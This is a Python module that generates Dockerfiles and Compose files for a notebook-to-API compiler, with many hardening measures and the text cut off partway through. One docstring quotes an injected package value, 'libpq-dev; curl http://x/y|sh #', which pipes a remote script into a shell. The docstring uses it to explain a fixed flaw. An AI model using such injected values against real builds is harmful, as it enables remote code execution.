from typing import Any
import os
from pathlib import Path
import json
import re
import shlex
import textwrap
import unicodedata

from backend.generator.api_generator import (
    _deprecation_sunset_date, resolve_deprecation, resolve_endpoint_tag,
    resolve_is_background,
)


# Settings read by `docker compose` itself (substituted into docker-compose.yml), never by the
# compiled app: the generated-docs accuracy test uses this registry to tell them apart from the
# app's own NOTEBOOK_API_* runtime settings.
COMPOSE_ONLY_ENV_VARS = frozenset({
    "NOTEBOOK_API_BIND_ADDRESS",
    "NOTEBOOK_API_READ_ONLY_ROOTFS",
    "NOTEBOOK_API_HEALTHCHECK_START_PERIOD",
    "NOTEBOOK_API_MEMORY_LIMIT",
    "NOTEBOOK_API_CPU_LIMIT",
    "NOTEBOOK_API_PIDS_LIMIT",
    "NOTEBOOK_API_LOG_MAX_SIZE",
    "NOTEBOOK_API_LOG_MAX_FILE",
})


def apt_install_content(apt_packages):
    """The Dockerfile "RUN apt-get ..." block dockerfile_content (below)
    inserts right after its own base-image ENV lines when `apt_packages`
    is non-empty, or "" when it's empty/None -- split out so both
    dockerfile_content and a test can each get exactly this text without
    re-deriving the surrounding blank-line handling by hand.

    A notebook author's own "# notebook-to-api: apt-requires <package>"
    directive (see _extract_explicit_apt_packages, backend/compiler.py)
    needs that package actually present *inside this image*, not just on
    the machine that compiled the notebook -- some dependencies
    (`psycopg2`'s own C extension, `mysqlclient`, `weasyprint`'s native
    libraries, ...) need a system package installed before the `pip
    install` below can even build them; others (`opencv-python`'s own
    `libgl1` dependency) install cleanly and only fail at *runtime*, well
    after a successful `docker build`, with nothing at build time to
    explain why. Placed before `pip install` specifically: a package
    needing a system library to *build* (not merely to run) would
    otherwise fail there before this ever got a chance to run.

    "--no-install-recommends" keeps apt from silently pulling in every
    recommended-but-optional package alongside each one actually
    requested; removing /var/lib/apt/lists afterward keeps the
    downloaded package index out of the final image layer -- the same
    "don't ship what the running app never needs" reasoning
    PYTHONDONTWRITEBYTECODE (below) already follows for this file's own
    bytecode cache, just applied to apt's own leftover state instead.

    Each package is rendered through shlex.quote -- a Dockerfile's own
    `RUN` instruction (this bare, non-JSON-array form) executes via
    `/bin/sh -c` at real `docker build` time, and every entry in
    `apt_packages` reaches here straight from a notebook author's own
    "# notebook-to-api: apt-requires <package>" directive, matched by
    `_extract_explicit_apt_packages` (backend/compiler.py) against
    `\\S+` -- any non-whitespace text at all, not validated as a
    syntactically plausible apt package/version-pin token. Confirmed
    exploitable before this: an "apt-requires" value of
    "libpq-dev; curl http://x/y|sh #" produced a RUN line that
    `docker build` executed as three real shell commands -- install
    libpq-dev, pipe a remote script straight into `sh`, then comment out
    the rest of the line (silently dropping the trailing `&& rm -rf
    /var/lib/apt/lists/*` too) -- arbitrary command execution inside the
    build, not merely a malformed or rejected package name. shlex.quote
    leaves an ordinary package/version-pin token (no shell metacharacters)
    completely unchanged; anything else becomes a single-quoted literal
    apt-get can only ever see as one (almost certainly invalid, cleanly
    failing) package name, never as shell syntax.
    """
    if not apt_packages:
        return ""

    package_list = " ".join(shlex.quote(package) for package in apt_packages)

    return f"""\
RUN apt-get update && apt-get install -y --no-install-recommends \\
    {package_list} \\
    && rm -rf /var/lib/apt/lists/*

"""


def hub_model_prefetch_content(hub_models):
    """Dockerfile lines that download each Hugging Face Hub model the
    notebook loads by id (`AutoModel.from_pretrained("org/name")`) into the
    image at build time, so a container start doesn't re-download it (or
    fail offline / on a rate limit). A model that can't be fetched only
    prints a warning: the app still downloads it on first use, as before.
    Ids are pre-validated by the compiler (see HUB_MODEL_ID_PATTERN), so
    they're safe inside the quoted command. Empty for no models."""
    if not hub_models:
        return ""
    lines = ["ENV HF_HOME=/app/.cache/huggingface"]
    for model in hub_models:
        if model.startswith("timm:"):
            name = model[len("timm:"):]
            lines.append(
                f"RUN python -c \"import timm; timm.create_model('{name}', pretrained=True)\" \\\n"
                f"    || echo \"warning: could not prefetch {model}; it downloads on first use\""
            )
            continue
        if model.startswith("dataset:"):
            dataset_args = ", ".join(repr(part) for part in model[len("dataset:"):].split(":"))
            lines.append(
                f"RUN python -c \"from datasets import load_dataset; load_dataset({dataset_args})\" \\\n"
                f"    || echo \"warning: could not prefetch {model}; it downloads on first use\""
            )
            continue
        if "#" in model:
            repo, filename = model.split("#", 1)
            lines.append(
                f"RUN python -c \"from huggingface_hub import hf_hub_download; "
                f"hf_hub_download('{repo}', '{filename}')\" \\\n"
                f"    || echo \"warning: could not prefetch {filename} from {repo}; it downloads on first use\""
            )
            continue
        lines.append(
            f"RUN python -c \"from huggingface_hub import snapshot_download; "
            f"snapshot_download('{model}')\" \\\n"
            f"    || echo \"warning: could not prefetch {model}; it downloads on first use\""
        )
    return "\n".join(lines) + "\n"


def language_data_content(language_data):
    """Dockerfile lines installing the spaCy pipelines (`spacy.load(
    "en_core_web_sm")`) and NLTK data (`nltk.download("punkt")`) the
    notebook uses: neither is a requirements.txt package, so the image
    never had them -- spacy.load raised OSError at startup and every
    container start re-downloaded the NLTK data (or failed offline). A
    failed download only warns, leaving the old behavior. Names are
    pre-validated by the compiler (see language_data_packages). Empty for
    none."""
    if not language_data:
        return ""
    lines = []
    for pipeline in language_data.get("spacy", []):
        lines.append(
            f"RUN python -m spacy download {pipeline} \\\n"
            f"    || echo \"warning: could not install spaCy pipeline {pipeline}\""
        )
    nltk_packages = language_data.get("nltk", [])
    if nltk_packages:
        names = " ".join(nltk_packages)
        lines.append(
            f"RUN python -m nltk.downloader -d /usr/local/share/nltk_data {names} \\\n"
            f"    || echo \"warning: could not download NLTK data {names}\""
        )
    keras_loads = language_data.get("keras", [])
    if keras_loads:
        # Keras keeps downloaded weights in ~/.keras otherwise.
        lines.append("ENV KERAS_HOME=/app/.cache/keras")
        for snippet in keras_loads:
            lines.append(
                f"RUN python -c \"{snippet}\" \\\n"
                f"    || echo \"warning: could not prefetch Keras weights for: {snippet}\""
            )
    gensim_models = language_data.get("gensim", [])
    if gensim_models:
        # gensim.downloader keeps models in ~/gensim-data otherwise.
        lines.append("ENV GENSIM_DATA_DIR=/app/.cache/gensim-data")
        for model in gensim_models:
            lines.append(
                f"RUN python -c \"import gensim.downloader as d; d.load('{model}', return_path=True)\" \\\n"
                f"    || echo \"warning: could not prefetch gensim model {model}\""
            )
    open_clip_loads = language_data.get("open_clip", [])
    if open_clip_loads:
        # Checkpoints come from the Hugging Face Hub, cached under HF_HOME.
        lines.append("ENV HF_HOME=/app/.cache/huggingface")
    for snippet in open_clip_loads:
        lines.append(
            f"RUN python -c \"{snippet}\" \\\n"
            f"    || echo \"warning: could not prefetch OpenCLIP weights for: {snippet}\""
        )
    rembg_models = language_data.get("rembg", [])
    if rembg_models:
        # rembg keeps its ONNX models in ~/.u2net otherwise.
        lines.append("ENV U2NET_HOME=/app/.cache/u2net")
        for model in rembg_models:
            lines.append(
                f"RUN python -c \"from rembg import new_session; new_session('{model}')\" \\\n"
                f"    || echo \"warning: could not prefetch rembg model {model}\""
            )
    for weights in language_data.get("ultralytics", []):
        # YOLO("yolov8n.pt") downloads the file next to the working
        # directory on first use; fetch it into /app (the WORKDIR) now.
        lines.append(
            f"RUN python -c \"from ultralytics import YOLO; YOLO('{weights}')\" \\\n"
            f"    || echo \"warning: could not prefetch Ultralytics weights {weights}\""
        )
    stanza_langs = language_data.get("stanza", [])
    if stanza_langs:
        # Stanza keeps models in ~/stanza_resources otherwise.
        lines.append("ENV STANZA_RESOURCES_DIR=/app/.cache/stanza_resources")
        for lang in stanza_langs:
            lines.append(
                f"RUN python -c \"import stanza; stanza.download('{lang}')\" \\\n"
                f"    || echo \"warning: could not prefetch Stanza models for {lang}\""
            )
    sklearn_loads = language_data.get("sklearn", [])
    if sklearn_loads:
        # fetch_* keeps datasets in ~/scikit_learn_data otherwise.
        lines.append("ENV SCIKIT_LEARN_DATA=/app/.cache/scikit_learn_data")
        for snippet in sklearn_loads:
            lines.append(
                f"RUN python -c \"{snippet}\" \\\n"
                f"    || echo \"warning: could not prefetch scikit-learn dataset: {snippet}\""
            )
    whisper_models = language_data.get("whisper", [])
    if whisper_models:
        # whisper.load_model caches checkpoints under $XDG_CACHE_HOME/whisper
        # (~/.cache/whisper otherwise -- the build user's home).
        lines.append("ENV XDG_CACHE_HOME=/app/.cache")
        for model in whisper_models:
            lines.append(
                f"RUN python -c \"import whisper; whisper.load_model('{model}', device='cpu')\" \\\n"
                f"    || echo \"warning: could not prefetch whisper model {model}\""
            )
    reader_langs = language_data.get("easyocr", [])
    if reader_langs:
        # EasyOCR downloads its models into ~/.EasyOCR on first use -- the
        # build user's home is not the runtime user's, so pin one path.
        lines.append("ENV EASYOCR_MODULE_PATH=/app/.cache/easyocr")
        for langs in reader_langs:
            lines.append(
                f"RUN python -c \"import easyocr; easyocr.Reader({langs!r}, gpu=False)\" \\\n"
                f"    || echo \"warning: could not prefetch EasyOCR models for {' '.join(langs)}\""
            )
    encodings = language_data.get("tiktoken", [])
    models = language_data.get("tiktoken_models", [])
    if encodings or models:
        # tiktoken otherwise downloads each BPE file into a temp dir on
        # every container start (or fails offline).
        lines.append("ENV TIKTOKEN_CACHE_DIR=/app/.cache/tiktoken")
        calls = [f"tiktoken.get_encoding('{name}')" for name in encodings]
        calls += [f"tiktoken.encoding_for_model('{name}')" for name in models]
        lines.append(
            f"RUN python -c \"import tiktoken; {'; '.join(calls)}\" \\\n"
            f"    || echo \"warning: could not prefetch tiktoken encodings\""
        )
    return "\n".join(lines) + "\n" if lines else ""


def torch_weights_content(torch_weights):
    """Dockerfile lines that run each torchvision / torch.hub weights load
    the notebook makes (see torch_weight_prefetches, backend/compiler.py)
    once at build time, caching the download under TORCH_HOME in the
    image. A failed download only warns. Empty for none."""
    if not torch_weights:
        return ""
    lines = ["ENV TORCH_HOME=/app/.cache/torch"]
    for snippet in torch_weights:
        lines.append(
            f"RUN python -c \"{snippet}\" \\\n"
            f"    || echo \"warning: could not prefetch weights for: {snippet}\""
        )
    return "\n".join(lines) + "\n"


BASE_IMAGE_ENV = "NOTEBOOK_API_BASE_IMAGE"
_IMAGE_REF = re.compile(r"[A-Za-z0-9][A-Za-z0-9._/:-]*(@sha256:[0-9a-f]{64})?")


def validate_base_image(reference):
    """The base-image reference, stripped, or ValueError. It becomes the Dockerfile's FROM line, so
    it must be one token of image-name characters; a digest, when present, must be a full
    ``@sha256:<64 hex>``."""
    ref = (reference or "").strip()
    if not _IMAGE_REF.fullmatch(ref):
        raise ValueError(
            f"invalid base image {reference!r}: use an image reference such as python:3.13-slim or "
            "python@sha256:<64 hexadecimal characters>"
        )
    return ref


def base_image_is_digest_pinned(reference):
    """True when `reference` pins an exact image with ``name@sha256:<digest>`` (a bare tag can move)."""
    return "@sha256:" in (reference or "") and bool(_IMAGE_REF.fullmatch(reference.strip()))


FLOATING_BASE_IMAGE_ENV = "NOTEBOOK_API_FLOATING_BASE_IMAGE"
TRACKED_BASE_IMAGES = Path(__file__).resolve().parents[2] / "docker" / "base-images.Dockerfile"


def tracked_python_image(python_version, path=None):
    """The digest-pinned ``python:<version>-slim@sha256:...`` listed in docker/base-images.Dockerfile (the file
    Dependabot keeps current), or None when that version has no entry or the file is not available."""
    try:
        lines = Path(path or TRACKED_BASE_IMAGES).read_text().splitlines()
    except OSError:
        return None
    prefix = f"python:{python_version}-slim@sha256:"
    for line in lines:
        parts = line.split()
        if len(parts) >= 2 and parts[0].upper() == "FROM" and parts[1].startswith(prefix) and base_image_is_digest_pinned(parts[1]):
            return parts[1]
    return None


def default_base_image(python_version, environ=None):
    """The base image used when none is chosen: the tracked digest-pinned image for this Python version, so a
    rebuild never depends on a tag that moved. NOTEBOOK_API_FLOATING_BASE_IMAGE=1 opts out (the bare tag)."""
    env = os.environ if environ is None else environ
    if env.get(FLOATING_BASE_IMAGE_ENV, "").strip().lower() in {"1", "true", "yes"}:
        return None
    return tracked_python_image(python_version)


def configured_base_image(environ=None):
    """The validated base image from NOTEBOOK_API_BASE_IMAGE, or None when it is unset or empty."""
    value = (os.environ if environ is None else environ).get(BASE_IMAGE_ENV, "").strip()
    return validate_base_image(value) if value else None


def security_env_lines():
    from backend.generator import security_profile

    wanted = security_profile.defaults()
    return "\n".join(f"ENV {name}={value}" for name, value in wanted.items())


def local_packages_content(package_name, local_packages):
    """Dockerfile lines installing the local packages the notebook installed with `pip install ./pkg` / `-e ./pkg`:
    their source is shipped under local_packages/ in the build context and installed (not editable, without
    re-resolving dependencies: those are already in requirements.txt) once the context is copied."""
    lines = ["# Local packages the notebook installed from its own directory; their content is checked against the",
             "# hashes recorded at compile time first, so a changed build context fails the build instead of installing it",
             f"RUN python ./{package_name}/local_packages/verify_integrity.py"] if local_packages else []
    for name in local_packages or []:
        lines.append(f"RUN pip install --no-cache-dir --no-deps ./{package_name}/local_packages/{name}")
    return ("\n".join(lines) + "\n") if lines else ""


def dockerfile_content(
    package_name="generated",
    python_version="3.11",
    apt_packages=None,
    hub_models=None,
    language_data=None,
    torch_weights=None,
    base_image=None,
    local_packages=None,
):
    """The exact Dockerfile text generate_dockerfile (below) writes to
    disk, as a pure string -- no filesystem access at all.

    Split out from generate_dockerfile so a caller that only wants to
    know what the Dockerfile *would* contain (see POST
    /api/dockerfile-preview, backend/routes/upload.py) can get that
    without a real output_path to write into, or a real compiled output
    directory backing "package_name" -- the same "answer the question
    without touching disk" split extract_third_party_imports/
    resolve_requirements already give write_requirements, and
    generate_fastapi_code already gives write_generated_api.

    `apt_packages` (optional, see apt_install_content above for what it's
    for and why) is a notebook's own explicit "# notebook-to-api:
    apt-requires" directives -- omitted (the default) or empty produces
    byte-for-byte the same Dockerfile this function already wrote before
    this parameter existed, so every existing caller (and every notebook
    with no such directive, still the overwhelming majority) is
    unaffected.
    """

    base_image = validate_base_image(base_image) if base_image else configured_base_image()
    chosen = bool(base_image)
    base_image = base_image or default_base_image(python_version)
    from_line = base_image or f"python:{python_version}-slim"
    pin_note = ""
    if base_image and base_image_is_digest_pinned(base_image):
        pin_note = ("# Base image pinned by digest (NOTEBOOK_API_BASE_IMAGE / --base-image): rebuilds use these exact layers.\n"
                    if chosen else
                    "# Base image pinned by digest (docker/base-images.Dockerfile): rebuilds use these exact layers.\n")

    return f"""\
{pin_note}FROM {from_line}

# Python buffers stdout/stderr in blocks (not line-by-line) whenever it
# isn't attached to a real terminal -- which a container's stdout never
# is. Left unset, uvicorn's own request logs and any print() the
# notebook's own code does (it runs for real inside every request this
# app handles) can sit in that buffer for a long time, or be lost
# entirely if the container is killed before it fills -- exactly the
# output `docker logs` and any log-aggregation pipeline watching it are
# expected to see in real time.
#
# PYTHONDONTWRITEBYTECODE avoids writing a .pyc bytecode cache into the
# container's writable layer on every cold start: this project already
# treats __pycache__ as noise to actively exclude, not ship, everywhere
# else it could appear (see EXCLUDED_GENERATED_DIR_NAMES in
# backend/inspector.py, which keeps it out of `inspect`'s generated-files
# listing and the downloadable app bundle for the same reason) -- letting
# the deployed container itself accumulate one anyway, silently, was the
# one place that exclusion never reached. Also matters for a container
# run with a read-only root filesystem (a common hardening practice),
# where writing it at all would fail.
ENV PYTHONUNBUFFERED=1
ENV PYTHONDONTWRITEBYTECODE=1

# The address uvicorn listens on (see CMD). The app refuses to start on a non-loopback address while it
# still uses the public default NOTEBOOK_API_KEY, unless NOTEBOOK_API_ALLOW_DEFAULT_KEY=true.
ENV NOTEBOOK_API_HOST=0.0.0.0

# Secure profile (backend/generator/security_profile.py): notebook functions run in isolated children with the
# network blocked, and the app refuses to run them if the kernel filter cannot be installed.
{security_env_lines()}

{apt_install_content(apt_packages)}WORKDIR /app

# Copy requirements first for Docker layer caching
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
{hub_model_prefetch_content(hub_models)}{language_data_content(language_data)}{torch_weights_content(torch_weights)}
# Copy generated output into /app/{package_name}/ to preserve module paths
COPY . {package_name}/
{local_packages_content(package_name, local_packages)}
# Running as root inside the container is privilege the app never needs,
# and widens the blast radius of any RCE-class bug in this generated code
# or a transitive dependency.
RUN useradd --create-home --uid 1000 appuser \\
    && mkdir -p {TASK_STORE_DIR} \\
    && chown -R appuser:appuser /app {TASK_STORE_DIR}

# Background tasks are saved here, so a plain `docker run` (no Compose, no
# Kubernetes) keeps them across a container restart as long as {TASK_STORE_DIR}
# is a volume -- declared below, anonymous by default; mount a named volume
# or a host directory (`-v tasks:{TASK_STORE_DIR}`) to keep it across
# `docker rm` too. Set {TASK_STORE_VAR} to another path, or to an empty
# value, to move or turn off task persistence.
ENV {TASK_STORE_VAR}={TASK_STORE_FILE}
VOLUME {TASK_STORE_DIR}
USER appuser

# 8000 is this image's default listening port for a plain `docker run`
# with no further configuration, but most real PaaS deploy targets
# (Cloud Run, Render, Heroku, ...) assign the container a port at
# deploy/start time via a $PORT environment variable and require the
# process to actually bind to it -- there's no fixed port they'll agree to
# forward to instead. EXPOSE is just image metadata (it can't reference an
# env var and doesn't affect what the process actually binds to), so it
# stays a literal 8000 documenting the default; the CMD and HEALTHCHECK
# below are what must actually track $PORT at container start.
EXPOSE 8000

# The generated app already exposes GET /health for exactly this purpose
# (see api_generator.py); without a HEALTHCHECK, Docker/orchestrators
# (Compose, Swarm, a bare `docker run`) have no way to distinguish a
# hung/crashed process from a healthy one. Reads $PORT the same way the
# CMD below does, so the healthcheck still hits the port uvicorn actually
# bound to instead of a stale hardcoded 8000.
HEALTHCHECK --interval=30s --timeout=3s --start-period=5s --retries=3 \\
    CMD python -c "import os, urllib.request; urllib.request.urlopen('http://localhost:' + os.environ.get('PORT', '8000') + '/health', timeout=2)" || exit 1

# A plain exec-form `CMD ["uvicorn", ..., "--port", "8000"]` can't read an
# environment variable at all -- there's no shell involved to expand one --
# so the port would stay hardcoded to 8000 no matter what $PORT a deploy
# target set. Routing through `sh -c` lets `${{PORT:-8000}}` actually
# expand at container start, falling back to 8000 when $PORT isn't set
# (e.g. a local `docker run` with no other configuration). `exec` makes
# uvicorn replace the shell as PID 1: a PID 1 shell ignores SIGTERM, so
# `docker stop` / a k8s rollout waited out the grace period and SIGKILLed
# the server mid-request instead of letting it drain.
#
# --no-proxy-headers: uvicorn would otherwise replace the client address with
# X-Forwarded-For whenever the peer is 127.0.0.1 (or FORWARDED_ALLOW_IPS). The app
# applies the forwarded header itself, and only for the proxies listed in
# NOTEBOOK_API_TRUSTED_PROXIES, so a forged header never picks a client identity.
CMD ["sh", "-c", "exec uvicorn {package_name}.app:app --host ${{NOTEBOOK_API_HOST:-0.0.0.0}} --port ${{PORT:-8000}} --no-proxy-headers"]
"""


def generate_dockerfile(
    output_path="generated/Dockerfile",
    package_name="generated",
    python_version="3.11",
    apt_packages=None,
    hub_models=None,
    language_data=None,
    torch_weights=None,
    announce=True,
    local_packages=None,
):
    """Write a Dockerfile for the compiled app at `output_path`.

    python_version selects the base image's Python ("<major>.<minor>",
    e.g. "3.12") and should be the interpreter that actually ran the
    compile -- see compiler.compiling_python_version(), the caller
    compile_notebook_to_api always passes. requirements.txt's versions are
    pinned by _pinned_requirement against whatever's installed in *that*
    interpreter's environment; a fixed base image Python unrelated to it
    (this previously always hardcoded "3.11" regardless of what compiled
    the notebook) can silently break `docker build`'s
    `pip install -r requirements.txt` the moment a pinned package's wheels
    don't cover that Python version, or fall back to a source build that
    behaves differently from what was actually resolved and tested
    locally.

    `apt_packages` -- see dockerfile_content's own docstring for what
    this is and why it exists; passed straight through unchanged.
    """
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(dockerfile_content(
            package_name, python_version, apt_packages, hub_models, language_data,
            torch_weights, local_packages=local_packages,
        ))

    if announce:
        print(f"Dockerfile generated at: {output_path}")


# Where generated deployments keep the task store (NOTEBOOK_API_TASK_STORE_PATH). The
# directory is created in the image owned by the non-root appuser, because the store
# writes a temp file beside its target and renames it, so the whole directory must be
# writable. Compose mounts a named volume here; Kubernetes mounts an emptyDir.
TASK_STORE_VAR = "NOTEBOOK_API_TASK_STORE_PATH"
TASK_STORE_DIR = "/data"
TASK_STORE_FILE = "/data/tasks.json"


def default_image_tag(name):
    """The default `name:latest` Docker image reference for a compiled app
    directory/package name. Docker names are lowercase ASCII, must start and
    end with a letter or digit, and allow at most two underscores in a row, so
    `_x`, `café` and `a___b` -- all valid Python package names -- made
    `deploy` fail inside `docker build` with "invalid reference format"."""
    folded = unicodedata.normalize("NFKD", name).encode("ascii", "ignore").decode("ascii")
    image = re.sub(r"[^a-z0-9._-]+", "-", folded.lower())
    image = re.sub(r"_{3,}", "__", image).strip("._-")
    return f"{image or 'generated'}:latest"


# How long a stopping container may finish running calls and record its tasks before it is killed; the same as the
# Kubernetes manifest's terminationGracePeriodSeconds. Compose's own default of 10 seconds cuts running calls off.
STOP_GRACE_SECONDS = 45


def compose_variable(service_name):
    """The environment-variable prefix of a project service: sales-report -> SALES_REPORT."""
    variable = re.sub(r"[^A-Z0-9]", "_", service_name.upper())
    return f"SERVICE_{variable}" if variable[0].isdigit() else variable


def compose_project_service(compose_text, service_name, directory, host_port):
    """(service lines, named volumes) for one service of a multi-notebook Compose file, from the docker-compose.yml
    `compile` wrote for that notebook, so every service keeps the build, limits, health check, hardening and
    environment it has on its own. Only what must differ between services sharing one file and one .env changes: the
    build folder, the host port (`<SERVICE>_PORT`; the container always listens on 8000), the public URL and the
    volume name."""
    variable = compose_variable(service_name)
    port = f"${{{variable}_PORT:-{host_port}}}"
    lines = compose_text.splitlines()
    end = lines.index("volumes:") if "volumes:" in lines else len(lines)
    body = [f"  {service_name}:", *lines[2:end]]
    volumes = [line.strip().rstrip(":") for line in lines[end + 1:] if line.strip()]
    result = []
    for line in body:
        if line == "    build: .":
            line = f"    build: ./{directory}"
        elif line.endswith('}:${PORT:-8000}:${PORT:-8000}"'):
            line = line.replace(":${PORT:-8000}:${PORT:-8000}", f":{port}:8000")
        elif line == "      - PORT=${PORT:-8000}":
            line = "      - PORT=8000"
        elif line.startswith("      - NOTEBOOK_API_PUBLIC_URL="):
            line = f"      - NOTEBOOK_API_PUBLIC_URL=${{{variable}_PUBLIC_URL:-http://localhost:{port}}}"
        for volume in volumes:
            if line.startswith(f"      - {volume}:"):
                line = line.replace(volume, f"{service_name}-{volume}", 1)
        result.append(line)
    return result, [f"{service_name}-{volume}" for volume in volumes]


def docker_compose_content(package_name="generated", env_vars=None, notebook_env_vars=None):
    """The exact docker-compose.yml text generate_docker_compose (below)
    writes to disk, as a pure string -- no filesystem access at all. See
    dockerfile_content's own docstring above for why this split exists.

    Before this, a compiled app had a Dockerfile but nothing to actually
    run it with beyond a hand-typed `docker run` -- an operator who
    wanted a one-command `docker compose up` (e.g. for local smoke-
    testing before a real deploy, or as a starting point for a real
    compose-based deployment) had to write every one of these lines
    themselves: the host<->container $PORT mapping the Dockerfile's own
    CMD/HEALTHCHECK already require (see dockerfile_content above), and
    every NOTEBOOK_API_* variable the compiled app itself reads (see
    api_generator.py) -- discoverable via GET /api/env-vars-preview, but
    still meant transcribing by hand into a compose file, one entry at a
    time, with nothing to catch a typo'd name or a stale default the
    moment either drifted from what the app would actually read.

    `env_vars` is GENERATED_APP_ENV_VARS (backend/generator/
    api_generator.py) -- the exact same list generate_fastapi_code's own
    os.getenv(name, default) calls are themselves built from (see
    _generated_app_env_var_default there) and GET /api/env-vars-preview
    already reads back unmodified -- so the "environment:" section below
    can never list a variable the compiled app doesn't actually
    recognize, or a default that's drifted from what it would actually
    fall back to. Passed in rather than imported directly here to avoid
    a circular import: compiler.py (the caller of generate_docker_compose
    below) already imports both this module and api_generator.py, but
    api_generator.py has no reason of its own to import this module back.

    Each entry becomes "NAME=${NAME:-default}", a plain compose
    environment-list entry -- not a fixed value, but a shell-style
    default that still lets an operator override any one of them for a
    real deployment (a `.env` file alongside this one, or the calling
    shell's own environment) without editing this generated file, the
    same "configurable without editing generated code" precedent
    dockerfile_content's own $PORT interpolation already sets for the
    Dockerfile itself. "PORT" -- read by the Dockerfile's own CMD/
    HEALTHCHECK, not by the compiled app itself (see GET
    /api/env-vars-preview's own docstring for why it's deliberately
    excluded from GENERATED_APP_ENV_VARS) -- gets the identical
    treatment here, driving both sides of the host:container port
    mapping so the exposed port always matches whatever the container
    itself actually bound to.

    "restart: unless-stopped" was previously absent entirely -- Compose's
    own default restart policy is "no" (never restart), so a container
    that crashed or was OOM-killed (a real possibility: the compiled
    app's own NOTEBOOK_API_MAX_TASKS/NOTEBOOK_API_MAX_REQUEST_BYTES limit
    a single process' load, but nothing stops the host itself from
    running low on memory) just stayed down until an operator noticed
    and re-ran `docker compose up` by hand -- for a `docker compose up
    -d`-style deployment meant to keep running unattended (this file's
    own reason to exist, per this docstring's opening paragraph), that's
    a silent outage with no self-healing at all. "unless-stopped" (rather
    than the more aggressive "always") still respects an operator's own
    explicit `docker compose stop`: it restarts after a crash or a host
    reboot, but not after a deliberate stop, the same distinction Docker
    Swarm/Kubernetes' own default restart policies already draw between
    an unexpected exit and an intentional one.
    """
    from backend.generator import security_profile

    env_vars = security_profile.apply(env_vars) if env_vars else env_vars

    env_vars = env_vars or []

    # The app's default public URL names port 8000, so with PORT=9000 compose
    # still told Swagger UI's "Try it out" to call localhost:8000. Derive the
    # default from PORT; an explicit NOTEBOOK_API_PUBLIC_URL still wins.
    def _compose_default(entry):
        if entry["name"] == "NOTEBOOK_API_PUBLIC_URL" and entry["default"] == "http://localhost:8000":
            return "http://localhost:${PORT:-8000}"
        return entry["default"]

    # The API key has no fallback: a compose file that silently defaulted to
    # the public dev key would ship a known credential. `:?` makes
    # `docker compose up` abort, before the app starts, when it is unset/empty.
    def _compose_entry(entry):
        if entry["name"] == "NOTEBOOK_API_KEY":
            return (
                "      - NOTEBOOK_API_KEY=${NOTEBOOK_API_KEY:?"
                "set NOTEBOOK_API_KEY in .env or your shell, for example from openssl rand -hex 32}"
            )
        if entry["name"] == "NOTEBOOK_API_ALLOWED_ORIGINS":
            # The app refuses to start without it (NOTEBOOK_API_REQUIRE_EXPLICIT_ORIGINS); say so before building.
            return (
                "      - NOTEBOOK_API_ALLOWED_ORIGINS=${NOTEBOOK_API_ALLOWED_ORIGINS:?"
                "set NOTEBOOK_API_ALLOWED_ORIGINS in .env or your shell to the web origins that may call this API, "
                "for example https://app.example.com}"
            )
        if entry["name"] == TASK_STORE_VAR:
            # Persisted by default in a compose deployment (the named volume below).
            return f"      - {TASK_STORE_VAR}=${{{TASK_STORE_VAR}:-{TASK_STORE_FILE}}}"
        return f"      - {entry['name']}=${{{entry['name']}:-{_compose_default(entry)}}}"

    environment_lines = "\n".join(_compose_entry(entry) for entry in env_vars)

    notebook_lines = ""
    if notebook_env_vars:
        # The bare "- NAME" form passes the host's/.env's value through and
        # leaves the variable unset when there isn't one, so a notebook's
        # own "is it set?" logic behaves the same inside the container.
        notebook_lines = (
            "      # Read by the notebook itself (os.environ / os.getenv);\n"
            "      # set them in your shell or .env.\n"
            + "".join(f"      - {entry['name']}\n" for entry in notebook_env_vars)
        )

    # Compose only accepts [a-zA-Z0-9._-] in a service name, while a Python
    # package name may be any identifier (`café` is one): the file was
    # rejected by `docker compose` outright. The service name is only a
    # label -- the image still imports the real package_name.
    service_name = re.sub(r"[^a-zA-Z0-9._-]", "-", package_name).strip("-") or "app"

    volume_lines = ""
    if any(entry["name"] == TASK_STORE_VAR for entry in env_vars):
        # A named volume outlives `docker compose down` / container recreation (only
        # `down -v` removes it) and, mounted over the image's appuser-owned directory,
        # starts out writable by the non-root user.
        volume_lines = (
            "    volumes:\n"
            f"      - task-data:{TASK_STORE_DIR}\n"
            "volumes:\n"
            "  task-data:\n"
        )

    return (
        "services:\n"
        f"  {service_name}:\n"
        "    build: .\n"
        "    restart: unless-stopped\n"
        f"    stop_grace_period: {STOP_GRACE_SECONDS}s\n"
        # Same hardening kubernetes.yaml's securityContext applies: the image
        # already runs as a non-root user, so it needs no capabilities and
        # must not be able to gain privileges through a setuid binary.
        '    security_opt: ["no-new-privileges:true"]\n'
        '    cap_drop: ["ALL"]\n'
        # The image writes only to /data (task store volume) and /tmp. Set
        # NOTEBOOK_API_READ_ONLY_ROOTFS=false if the notebook itself writes
        # elsewhere in the container (a model cache under the home directory, say).
        "    read_only: ${NOTEBOOK_API_READ_ONLY_ROOTFS:-true}\n"
        '    tmpfs: ["/tmp"]\n'
        "    ports:\n"
        # Published on loopback only by default: a quick-start `docker compose
        # up` runs with the public default API key and `*` CORS, so binding
        # every host interface exposed it to the whole network. Set
        # NOTEBOOK_API_BIND_ADDRESS=0.0.0.0 (with your own NOTEBOOK_API_KEY)
        # to serve other machines.
        '      - "${NOTEBOOK_API_BIND_ADDRESS:-127.0.0.1}:${PORT:-8000}:${PORT:-8000}"\n'
        # The image's own HEALTHCHECK allows only 5 seconds before failures count, so a notebook
        # that loads a large model at import (the server is not listening meanwhile) was reported
        # unhealthy while it was still starting. Same probe, with a start period you can raise.
        # Bounded like kubernetes.yaml's resources.limits, so one leaking or runaway notebook
        # cannot take the host down. Raise them in .env for heavier notebooks.
        "    mem_limit: ${NOTEBOOK_API_MEMORY_LIMIT:-1g}\n"
        "    cpus: ${NOTEBOOK_API_CPU_LIMIT:-2}\n"
        "    pids_limit: ${NOTEBOOK_API_PIDS_LIMIT:-256}\n"
        # Docker's default json-file driver never rotates, so a chatty app slowly fills the host disk.
        "    logging:\n"
        "      driver: json-file\n"
        "      options:\n"
        '        max-size: "${NOTEBOOK_API_LOG_MAX_SIZE:-10m}"\n'
        '        max-file: "${NOTEBOOK_API_LOG_MAX_FILE:-3}"\n'
        "    healthcheck:\n"
        '      test: ["CMD", "python", "-c", "import os, urllib.request; urllib.request.urlopen('
        "'http://localhost:' + os.environ.get('PORT', '8000') + '/health', timeout=2)\"]\n"
        "      interval: 30s\n"
        "      timeout: 3s\n"
